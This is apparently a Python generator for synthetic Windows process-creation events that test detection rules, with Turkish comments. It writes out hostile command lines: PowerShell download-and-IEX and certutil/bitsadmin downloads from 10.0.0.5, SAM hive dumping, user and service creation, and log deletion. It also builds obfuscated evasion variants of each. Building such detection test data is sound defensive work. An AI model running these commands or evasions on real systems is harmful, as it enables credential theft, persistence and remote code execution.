# BENIOKU: Varyasyon seti v2 (K-45). v1 (olaylar.py) degismez. (1) v1 olaylarinin alt gruplari, (2) eslestirilmis yeni
# olaylar: her kuralin temel komutu ve tek ozelligi degistirilmis bicimleri. Sentetiktir, modele gosterilmez, calistirilmaz.
# Kullanim: py -3.13 kodlar\varyasyon\olaylar_v2.py  -> veriler/varyasyon/olaylar_v2.json
import base64, json, os, sys
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from olaylar import OLAY, o, S32, PS, H
SW = 'C:\\Windows\\SysWOW64\\'
PS32 = SW + 'WindowsPowerShell\\v1.0\\powershell.exe'
FW = 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe'
PUB = 'C:\\Users\\Public\\'

# ---- v1 alt gruplari: hedef olaylar aciklamasina gore; kapsam disi olaylar 'benzer_zararsiz' ('normal' haric)
V1 = {'buyuk harf, anahtar sonda': ['harf', 'sira'], 'net1, ek anahtar': ['sira', 'yol'], 'tirnakli ad': ['bosluk'],
      'tirnakli yol, anahtarsiz': ['yol', 'bosluk'], 'UNC yol, tire anahtar': ['harf', 'yol'], 'buyuk harf': ['harf'],
      'uzak sunucu, tirnakli ad': ['sira', 'bosluk'], 'tam yol': ['yol'], 'kisa -enc': ['kodlama'],
      'pwsh, tam ad': ['kodlama'], 'egik cizgi, en kisa': ['kodlama'], 'Invoke-WebRequest yuku': ['kodlama'],
      'Invoke-Command yuku': ['kodlama'], 'UTF-8 yuk': ['kodlama'], 'kisaltma -exec': ['kodlama'],
      'egik cizgi, tirnakli': ['bosluk'], 'ters tirnak gizleme': ['kodlama', 'harf'], 'erase buyuk harf': ['harf'],
      'zincirli': ['zincir'], 'uzak sunucu': ['sira'], 'anahtar sirasi farkli': ['sira', 'yol'],
      'en tire, ftp': ['kodlama'], 'SysWOW64': ['yol'], 'Public, 32 bit': ['yol'],
      'buyuk harf, SECURITY': ['harf'], 'tirnakli': ['bosluk']}
for x in OLAY:
    if x['niyet_etiket'] == H:
        x['alt_grup'] = V1.get(x['varyasyon'], ['diger'])
    else:
        x['alt_grup'] = ['diger'] if x['varyasyon'] == 'normal' else ['benzer_zararsiz']


def karisik(s):
    """Harfleri sirayla buyuk/kucuk yapar (base64 iceren komutlarda yalniz anahtarlara uygulanir)."""
    return ''.join(c.upper() if i % 2 else c.lower() for i, c in enumerate(s))


def bosluk(s):
    return s.replace(' ', '    ')


# kural: (Image, OriginalFileName, temel komut, sira, yol icin Image, yol komutu, kodlama, zincir)
# kodlama: PowerShell/cmd kurallarinda yazim gizleme; digerlerinde adi degistirilmis program (OriginalFileName ayni)
B64 = lambda s: base64.b64encode(s.encode('utf-16-le')).decode()
KESIF, INV = B64('whoami /all'), B64('Invoke-Command -ScriptBlock {gps}')
TMP = 'C:\\Users\\ali\\AppData\\Local\\Temp\\'
INDIR = "(New-Object Net.WebClient).DownloadString('http://10.0.0.5/a.ps1')"
E = {
    'net_user_add': dict(img=S32 + 'net.exe', ofn='net.exe', temel='net user destek1 Parola123 /add',
        sira='net user /add destek1 Parola123', yol=(SW + 'net.exe', SW + 'net.exe user destek1 Parola123 /add'),
        kodlama=(PUB + 'n.exe', 'n.exe user destek1 Parola123 /add')),
    'regedit_import_keys': dict(img='C:\\Windows\\regedit.exe', ofn='REGEDIT.EXE', temel='regedit.exe /s C:\\temp\\a.reg',
        sira='regedit.exe C:\\temp\\a.reg /s', yol=(SW + 'regedit.exe', SW + 'regedit.exe /s ..\\a.reg'),
        kodlama=(PUB + 'r.exe', 'r.exe /s C:\\temp\\a.reg')),
    'schtasks_creation': dict(img=S32 + 'schtasks.exe', ofn='schtasks.exe', temel='schtasks /create /tn Bakim /tr C:\\t\\b.exe /sc daily',
        sira='schtasks /tn Bakim /sc daily /tr C:\\t\\b.exe /create',
        yol=(SW + 'schtasks.exe', SW + 'schtasks.exe /create /tn Bakim /tr ..\\b.exe /sc daily'),
        kodlama=(PUB + 's.exe', 's.exe /create /tn Bakim /tr C:\\t\\b.exe /sc daily')),
    'sc_stop_service': dict(img=S32 + 'sc.exe', ofn='sc.exe', temel='sc stop Spooler', sira='sc \\\\sunucu1 stop Spooler',
        yol=(SW + 'sc.exe', SW + 'sc.exe stop Spooler'), kodlama=(PUB + 'h.exe', 'h.exe stop Spooler')),
    'powershell_encode': dict(img=PS, ofn='PowerShell.EXE', temel=f'powershell.exe -NoProfile -EncodedCommand {KESIF}',
        sira=f'powershell.exe -EncodedCommand {KESIF} -NoProfile', harf=karisik('powershell.exe -NoProfile -EncodedCommand') + f' {KESIF}',
        yol=(PS32, f'"{PS32}" -NoProfile -EncodedCommand {KESIF}'), kodlama=f'powershell.exe -NoProfile \u2013enco {KESIF}',
        zincir=f'powershell.exe -c "hostname; powershell -EncodedCommand {KESIF}"'),
    'powershell_base64_invoke': dict(img=PS, ofn='PowerShell.EXE', temel=f'powershell.exe -NoProfile -EncodedCommand {INV}',
        sira=f'powershell.exe -EncodedCommand {INV} -NoProfile', harf=karisik('powershell.exe -NoProfile -EncodedCommand') + f' {INV}',
        yol=(PS32, f'"{PS32}" -NoProfile -EncodedCommand {INV}'), kodlama=f'powershell.exe -NoProfile \u2013enco {INV}',
        zincir=f'powershell.exe -c "hostname; powershell -EncodedCommand {INV}"'),
    'powershell_set_policies_to_unsecure_level': dict(img=PS, ofn='PowerShell.EXE', temel='powershell.exe -ExecutionPolicy Bypass -File C:\\t\\k.ps1',
        sira='powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File C:\\t\\k.ps1',
        yol=(PS32, f'"{PS32}" -ExecutionPolicy Bypass -File .\\k.ps1'), kodlama='powershell.exe \u2013ep Bypass -File C:\\t\\k.ps1',
        zincir='powershell.exe -c "hostname; Set-ExecutionPolicy Bypass -Scope Process; C:\\t\\k.ps1"'),
    'sysinternals_sysmon_config_update': dict(img='C:\\Windows\\Sysmon64.exe', ofn='Sysmon.exe', temel='Sysmon64.exe -c C:\\t\\s.xml',
        yol=('C:\\Araclar\\Sysmon64.exe', 'C:\\Araclar\\Sysmon64.exe -c ..\\s.xml'), kodlama=(PUB + 'm.exe', 'm.exe -c C:\\t\\s.xml')),
    'susp_local_system_owner_account_discovery': dict(img=S32 + 'whoami.exe', ofn='whoami.exe', temel='whoami /all /fo list',
        sira='whoami /fo list /all', yol=(SW + 'whoami.exe', SW + 'whoami.exe /all /fo list'),
        kodlama=(PUB + 'w.exe', 'w.exe /all /fo list')),
    'powershell_download_iex': dict(img=PS, ofn='PowerShell.EXE', temel=f'powershell.exe -c "IEX {INDIR}"',
        sira=f'powershell.exe -c "{INDIR} | IEX"', yol=(PS32, f'"{PS32}" -c "IEX {INDIR}"'),
        kodlama='powershell.exe -c "I`EX ' + INDIR.replace('Download', 'Down`load') + '"',
        zincir=f'powershell.exe -c "hostname; IEX {INDIR}; whoami"'),
    'cmd_del_execution': dict(img=S32 + 'cmd.exe', ofn='Cmd.Exe', temel='cmd.exe /c del /f /q C:\\temp\\iz.log',
        sira='cmd.exe /c del C:\\temp\\iz.log /q /f', yol=(SW + 'cmd.exe', SW + 'cmd.exe /c del /f /q ..\\iz.log'),
        kodlama='cmd.exe /c d^el /f /q C:\\temp\\iz.log', zincir='cmd.exe /c whoami && del /f /q C:\\temp\\iz.log'),
    'sc_create_service': dict(img=S32 + 'sc.exe', ofn='sc.exe', temel='sc create Svc1 binPath= C:\\t\\s.exe start= auto',
        sira='sc create Svc1 start= auto binPath= C:\\t\\s.exe', yol=(SW + 'sc.exe', SW + 'sc.exe create Svc1 binPath= C:\\t\\s.exe start= auto'),
        kodlama=(PUB + 'h.exe', 'h.exe create Svc1 binPath= C:\\t\\s.exe start= auto')),
    'certutil_download': dict(img=S32 + 'certutil.exe', ofn='CertUtil.exe', temel='certutil -urlcache -split -f http://10.0.0.5/a.exe a.exe',
        sira='certutil -f -split -urlcache http://10.0.0.5/a.exe a.exe',
        yol=(SW + 'certutil.exe', SW + 'certutil.exe -urlcache -split -f http://10.0.0.5/a.exe ..\\a.exe'),
        kodlama=(PUB + 'c.exe', 'c.exe -urlcache -split -f http://10.0.0.5/a.exe a.exe')),
    'bitsadmin_download': dict(img=S32 + 'bitsadmin.exe', ofn='bitsadmin.exe',
        temel='bitsadmin /transfer is1 /download /priority high http://10.0.0.5/a.exe C:\\t\\a.exe',
        sira='bitsadmin /transfer is1 /priority high /download http://10.0.0.5/a.exe C:\\t\\a.exe',
        yol=(SW + 'bitsadmin.exe', SW + 'bitsadmin.exe /transfer is1 /download /priority high http://10.0.0.5/a.exe C:\\t\\a.exe'),
        kodlama=(PUB + 'b.exe', 'b.exe /transfer is1 /download /priority high http://10.0.0.5/a.exe C:\\t\\a.exe')),
    'csc_susp_dynamic_compilation': dict(img=FW, ofn='csc.exe', temel=f'csc.exe /noconfig /out:{TMP}x.dll {TMP}x.cs',
        sira=f'csc.exe {TMP}x.cs /out:{TMP}x.dll /noconfig',
        yol=(FW.replace('Framework64', 'Framework'), FW.replace('Framework64', 'Framework') + f' /noconfig /out:{TMP}x.dll {TMP}x.cs'),
        kodlama=(PUB + 'd.exe', f'd.exe /noconfig /out:{TMP}x.dll {TMP}x.cs')),
    'hostname_execution': dict(img=S32 + 'HOSTNAME.EXE', ofn='hostname.exe', temel='hostname', bosluk='hostname    ',
        yol=(SW + 'HOSTNAME.EXE', SW + 'HOSTNAME.EXE'), kodlama=(PUB + 'a.exe', 'a.exe')),
    'reg_dumping_sensitive_hives': dict(img=S32 + 'reg.exe', ofn='reg.exe', temel='reg save HKLM\\SAM C:\\t\\sam.hiv',
        yol=(SW + 'reg.exe', SW + 'reg.exe save HKLM\\SAM ..\\sam.hiv'), kodlama=(PUB + 'g.exe', 'g.exe save HKLM\\SAM C:\\t\\sam.hiv')),
}
YENI = []
for kural, d in E.items():
    d.setdefault('harf', karisik(d['temel']))
    d.setdefault('bosluk', bosluk(d['temel']))
    for alt in ('temel', 'sira', 'harf', 'yol', 'bosluk', 'kodlama', 'zincir'):
        if alt in d:
            img, cl = d[alt] if isinstance(d[alt], tuple) else (d['img'], d[alt])
            YENI.append(dict(o(kural, H, img, cl, d['ofn'], 'eslestirilmis'), alt_grup=[alt]))

if __name__ == '__main__':
    out = [dict(x, surum='v1', anahtar=f'v{i:03d}') for i, x in enumerate(OLAY)]
    out += [dict(x, surum='v2', anahtar=f'w{i:03d}') for i, x in enumerate(YENI)]
    p = os.path.join('veriler', 'varyasyon', 'olaylar_v2.json')
    json.dump(out, open(p, 'w', encoding='utf-8'), ensure_ascii=False, indent=1)
    print(len(OLAY), 'v1 +', len(YENI), 'v2 ->', p)
